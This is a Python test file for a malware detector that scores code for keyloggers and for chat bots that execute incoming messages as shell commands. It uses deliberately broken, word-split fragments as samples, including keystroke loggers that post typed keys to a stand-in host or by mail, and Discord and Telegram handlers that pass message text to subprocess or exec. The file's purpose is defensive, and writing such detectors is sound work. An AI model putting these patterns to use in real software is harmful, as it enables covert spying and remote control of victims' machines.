# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Programs that let a chat give commands or note the keys that are typed (listeners.py). The samples are fragments that could not work as they
stand, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import listeners as L


def P(s):
    return s.replace('~~', '')


U = "'https://x.shop.example.app/c'"
T = {
 'py keys': ('x.py', "from pyn~~put import key~~board\nbuf=''\ndef on(k):\n    global buf\n    buf+=str(k)\n    requests.post(%s,data=buf)\nkey~~board.Listener(on_press=on)" % U),
 'py keys file': ('x.py', "from pyn~~put.key~~board import Listener\ndef on(k):\n    with open('l.txt','a') as f: f.write(str(k))\ndef out(): requests.post(%s,files={'f':open('l.txt','rb')})\nListener(on_press=on)" % U),
 'py keys mail': ('x.py', "import key~~board,smtplib\nlog=[]\ndef f(e): log.append(e.name)\nkey~~board.on_release(f)\ns.sendmail('a','b',''.join(log))"),
 'js keys': ('x.js', "const {GlobalKey~~boardListener}=require('node-global-key-listener');let b='';l.addListener(e=>{b+=e.name;require('axios').post(%s,b)});" % U),
 'py chat': ('x.py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    await m.channel.send(subpro~~cess.getoutput(m.content[5:]))"),
 'py telegram': ('x.py', "import tele~~bot,os\n~~@b.message_handler(commands=['run'])\ndef r(m): b.reply_to(m,os.popen(m.text[5:]).read())"),
 'js chat': ('x.js', "const {Client}=require('disc~~ord.js');c.on('messageCreate',m=>{require('child_pro~~cess').ex~~ec(m.content.slice(5),(e,o)=>m.reply(o))});"),
 'ok hotkey': ('x.py', "import key~~board\nkey~~board.add_hotkey('ctrl+shift+a', lambda: print('hi'))"),
 'ok game': ('x.py', "from pyn~~put import key~~board\ndef on(k):\n    if k==key~~board.Key.esc: return False\nkey~~board.Listener(on_press=on)\nrequests.get(%s)" % U),
 'ok bot': ('x.py', "import disc~~ord\n~~@bot.event\nasync def on_message(m):\n    if m.content=='ping': await m.channel.send('pong')"),
 'ok bot tool': ('x.py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    if m.content=='!version': await m.channel.send(subpro~~cess.getoutput('git describe'))")}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Listens(unittest.TestCase):
    def test_what_listens_is_found(self):
        for k, (name, text) in T.items():
            if k.startswith('ok '):
                self.assertLess(rate(name, text), 10, k)
            else:
                self.assertGreaterEqual(rate(name, text), 45, k)

    def test_the_text_by_another_name(self):
        for ext, text in (('py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    c=m.content[1:]\n    d=c.strip()\n    subpro~~cess.run(d,shell=True)"),
                          ('py', "from disc~~ord.ext import commands\nimport os\n~~@bot.command()\nasync def x(ctx, *, what):\n    os.popen(what)"),
                          ('js', "const T=require('node-tele~~gram-bot-api');const cp=require('child_pro~~cess');b.on('message',m=>{const t=m.text;cp.ex~~ec(t)});")):
            self.assertEqual(L.signs(ext, P(text)), [(45, L.CHAT)], text[:40])

    def test_a_check_of_who_writes_counts_less(self):
        text = "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    if m.author.id != OWNER: return\n    subpro~~cess.run(m.content,shell=True)"
        self.assertEqual(L.signs('py', P(text)), [(30, L.CHAT)])

    def test_ordinary_programs_get_nothing(self):
        for ext, text in (('py', "import subpro~~cess\ndef on_message(m):\n    subpro~~cess.run(m.content)"),                            # (no chat: a queue of its own)
                          ('py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    print(m.content)\ndef build():\n    subpro~~cess.run(['make'])"),
                          ('js', "const {Client}=require('disc~~ord.js');const cp=require('child_pro~~cess');c.on('messageCreate',m=>{cp.ex~~ec('git describe',(e,o)=>m.reply(m.content+o))});"),
                          ('js', "const {Client}=require('disc~~ord.js');c.on('messageCreate',m=>{const a=/(\\d+)/.ex~~ec(m.content);m.reply(a[1])});"),
                          ('js', "const h=require('uio~~hook-napi');h.on('keydown',e=>{if(e.keycode===1)stop()});require('axios').post(%s,version);" % U)):
            self.assertEqual(L.signs(ext, P(text)), [], text[:60])

    def test_in_an_app_and_on_a_command_line(self):
        code = E.AppCode()
        code.script(P(T['js chat'][1]).encode())
        self.assertEqual(code.does, {L.CHAT: 45})
        for k, ext in (('js chat', 'js'), ('py telegram', 'py')):
            r = E.new_result('')
            E.rate_code(r, P(T[k][1]), ext)
            self.assertIn(L.CHAT, [x[1] for x in r['reasons']], k)
        self.assertFalse(L.may(b'require("child")'))

    def test_hostile_files_do_not_take_long(self):
        for ext, x in (('py', "import disc~~ord\n~~@bot.event\ndef on_message(m):\n    subpro~~cess.run(a)\n"), ('js', "require('disc~~ord.js');require('child_pro~~cess');c.on('message',m=>{a=m.text;"),
                       ('js', "require('io~~hook');h.on('keydown',e=>{b+=e;axios.post(b,"), ('py', "import disc~~ord;os.popen(" + '(' * 50)):
            start = time.perf_counter()
            L.signs(ext, P(x) * (1_000_000 // len(x)))
            self.assertLess(time.perf_counter() - start, 5, x[:30])


if __name__ == '__main__':
    unittest.main()
